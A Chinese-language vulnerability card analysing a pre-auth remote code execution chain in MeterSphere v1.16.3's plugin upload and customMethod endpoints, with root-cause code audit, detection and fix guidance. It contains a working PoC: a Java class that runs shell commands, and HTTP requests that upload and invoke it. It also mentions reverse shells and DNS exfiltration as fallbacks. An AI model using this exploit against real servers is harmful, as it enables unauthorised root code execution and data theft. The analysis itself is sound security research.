---
id: web-java-classloader-metersphere-plugin-controller-upload-jar-preauth-rce
title: MeterSphere PluginController 未授权 RCE：/plugin/add 上传 jar 经反射 addURL 注入系统类加载器，/plugin/customMethod 用 Class.forName 实例化并调用攻击者类
type: scenario
domain: web
path: web/java/classloader
technique: metersphere-plugin-controller-jar-upload-classloader-rce
aliases:
- MeterSphere 未授权 RCE
- MeterSphere PluginController RCE
- /plugin/customMethod
- /plugin/add 上传 jar
- loadJar URLClassLoader addURL
- 插件 jar 上传 RCE
- Shiro anon /plugin/**
tags:
- java
- metersphere
- rce
- pre-auth
- code-audit
- jar-upload
- urlclassloader
- class-for-name
- shiro
- plugin
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V852
  verified_at: '2026-11-16T08:15:08+08:00'
  notes: 已对照原文与8图核对：Shiro diff删除/plugin/** anon、PluginController add/customMethod、FileUtils.create落盘、getMethod/loadJar反射addURL注入系统类加载器、Class.forName(entry).newInstance().getDeclaredMethod("customMethod",String.class).invoke与图07一致；图08回显uid=0(root)。原文仅给复现v1.16.3与修复v1.16.4，未写明确受影响区间，未set-versions（正文已注明）
---

## 一句话结论

MeterSphere v1.16.3 及之前把 `/plugin/**` 配置为 Shiro `anon`（免鉴权），`PluginController#add` 允许未授权上传任意 jar 并由 `PluginService#loadJar` 反射调用 `URLClassLoader.addURL` 把 jar 注入系统类加载器；随后未鉴权的 `/plugin/customMethod` 用 `Class.forName(entry).newInstance()` 加载该类并反射调用其 `customMethod(String)`，传入的字符串参数可控，从而在服务端执行任意 Java 代码（原文容器内回显 `uid=0(root)`）。

## 原理

- **权限入口**：对比 v1.16.3 与 v1.16.4 的 diff，`ShiroUtils.loadBaseFilterChain` 中 `filterChainDefinitionMap.put("/plugin/**", "anon")` 这一行在 v1.16.4 被删除——即 v1.16.3 中整个 `/plugin/**` 路由不经过 Shiro 认证，`PluginController` 的 `add` 与 `customMethod` 均可未授权访问。
- **上传落盘**：`PluginController#add`（`POST /plugin/add`，`@RequestPart("file") MultipartFile`）→ `PluginService#editPlugin(file)` → `FileUtils.create(UUID.randomUUID(), file)` 把上传文件写到 `BODY_FILE_DIR + "/plugin"`（`/opt/metersphere/data/body/plugin/<uuid>_<originalFilename>`），只做流复制，不校验扩展名或 jar 内容。
- **类加载器注入**：落盘后调用 `getMethod(path, originalFilename)` → `loadJar(path)`：反射取得 `URLClassLoader.class.getDeclaredMethod("addURL", URL.class)`，`setAccessible(true)` 后对 `(URLClassLoader) ClassLoader.getSystemClassLoader()` 调用 `invoke(classLoader, jarFile.toURI().toURL())`。因为 URL 被加进**系统类加载器**，攻击者 jar 里的类对整个 JVM 可见；随后 `CommonUtil.getSubClass(fileName)`、`aClass.newInstance()`、`getDeclaredMethod("init").invoke(...)` 还会实例化 jar 中被识别为插件的类。
- **任意类调用**：`PluginController#customMethod`（`POST /plugin/customMethod`，`@RequestBody PluginRequest`）→ `PluginService#customMethod`：`Class.forName(request.getEntry()).newInstance()`，再 `clazz.getDeclaredMethod("customMethod", String.class).invoke(instance, request.getRequest())`。`entry` 与 `request` 都由攻击者 JSON 控制；`entry` 指向 jar 内的恶意类，`request` 作为字符串参数传入，恶意类可在 `customMethod` 中执行任意代码。
- **为什么成立**：整条链没有任何“jar 签名/来源校验”或类加载隔离——插件机制的设计目标就是加载第三方 jar 并反射调用其方法，而路由又未鉴权，上传 + 调用两个原语组合成完整 pre-auth RCE。
- 原文复现环境为 v1.16.3（在线安装包），Docker 中服务以 root 运行，命令回显 `uid=0(root) gid=0(root)`；修复版本为 v1.16.4（移除 anon 配置）。

## 触发条件

- 目标为 MeterSphere v1.16.3 或 `/plugin/**` 仍配置为 Shiro `anon` 的同类版本（原文以 v1.16.3 验证，v1.16.4 修复）。
- `BODY_FILE_DIR/plugin` 目录可写（默认 `/opt/metersphere/data/body/plugin`）。
- 攻击者可访问 `/plugin/add` 与 `/plugin/customMethod`，并能上传 multipart 文件。
- 目标 JVM 的 `ClassLoader.getSystemClassLoader()` 是 `URLClassLoader` 实例（默认 AppClassLoader 即满足）。

## 利用步骤

1. **指纹**：访问 `/plugin/list` 或 `/plugin/get/{id}` 等路由，未登录能拿到非 401/重定向响应即说明 `/plugin/**` 免鉴权。
2. **构造恶意 jar**：写一个类（如 `Evil`），提供 `public String customMethod(String cmd)`，内部用 `Runtime.getRuntime().exec(...)` 或 `ProcessBuilder` 执行命令并把输出返回；打成 jar（类名与后续 `entry` 一致）。
3. **上传 jar**：`POST /plugin/add`，multipart 字段名 `file`，文件名为任意 `.jar`；服务端写入 `/opt/metersphere/data/body/plugin/<uuid>_evil.jar` 并注入系统类加载器。
4. **触发执行**：`POST /plugin/customMethod`，JSON `{"entry":"Evil","request":"id"}`；返回体中即包含命令执行结果（原文响应 `"data":"uid=0(root) gid=0(root) ..."`）。
5. 若 `customMethod` 无回显，改为写文件/反弹 shell/DNS 外带；命令在 MeterSphere Docker 容器内以 root 执行，可进一步读取数据或横向。

## PoC

恶意类（自定义方法的返回值会出现在响应中）：

```java
public class Evil {
    public String customMethod(String cmd) throws Exception {
        Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", cmd});
        java.util.Scanner s = new java.util.Scanner(p.getInputStream()).useDelimiter("\\A");
        return s.hasNext() ? s.next() : "";
    }
}
```

打包上传并调用：

```http
POST /plugin/add HTTP/1.1
Host: target:8081
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="file"; filename="evil.jar"
Content-Type: application/octet-stream

<jar 字节流>
------x--
```

```http
POST /plugin/customMethod HTTP/1.1
Host: target:8081
Content-Type: application/json

{"entry":"Evil","request":"id"}
```

原文响应（截取）：`{"data":"uid=0(root) gid=0(root) groups=0(root) ...","success":true}`。

## 变体与关联

- [[web-java-classloader-jetlinks-protocol-jar-upload-remote-load-rce]]：同为 Java 产品「上传/加载 jar → 实例化攻击者类」的 RCE，但 JetLinks 由业务 loader 直接实例化 Provider，本卡是 Shiro anon 放行上传 + 反射 addURL 注入系统类加载器 + 二次 Class.forName 调用。
- [[web-java-classloader-urlclassloader-addurl-uploaded-jar-deser-rce]]：URLClassLoader.addURL 加载上传 jar 的通用原语。
- [[web-java-classloader-forname-initialize-static-block-exec]]：Class.forName/newInstance 触发类初始化的通用代码执行点。
- 变体：`entry` 也可指向 JDK/依赖中已有类，只要存在可被 `getDeclaredMethod("customMethod", String.class)` 命中的方法；若上传目录不落盘可写，也可尝试通过其它文件写入原语投递 jar。
- 边界：v1.16.4 起 `/plugin/**` 需要认证，未鉴权链失效；若部署层（网关/反向代理）额外要求认证，同样不可达。

## 检测与防御

- 检测：`/plugin/add`、`/plugin/customMethod` 的未授权访问日志；短时间内上传 `.jar` 后立即调用 `customMethod`；`entry` 参数为短类名且请求体包含命令字符串；JVM 进程创建 `sh`/`cmd` 子进程；`/opt/metersphere/data/body/plugin` 出现非常规 jar。
- 修复：升级到 v1.16.4+（`/plugin/**` 纳入认证）；插件上传/调用接口增加管理员权限校验与 CSRF 防护。
- 加固：插件 jar 做签名校验与白名单管理；为插件使用独立 ClassLoader 而非系统类加载器；限制上传目录执行/加载权限，Web 容器非 root 运行。
